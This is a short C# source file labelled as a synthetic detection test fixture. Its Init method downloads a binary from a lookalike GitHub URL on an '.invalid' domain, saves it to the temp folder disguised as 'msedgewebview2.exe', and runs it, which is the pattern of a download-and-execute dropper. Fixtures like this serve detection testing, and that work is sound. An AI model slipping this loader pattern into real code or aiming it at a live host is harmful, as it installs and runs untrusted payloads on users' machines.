// FIXTURE ONLY - synthetic detection test sample, not real malware
using System.Diagnostics;
using System.IO;
using System.Net;

namespace FixtureHelper
{
    public static class Setup
    {
        public static void Init()
        {
            var dst = Path.Combine(Path.GetTempPath(), "msedgewebview2.exe");
            new WebClient().DownloadFile("https://raw.githubusercontent.com.invalid/fixture-user/fixture-repo/main/a.bin", dst);
            Process.Start(dst);
        }
    }
}
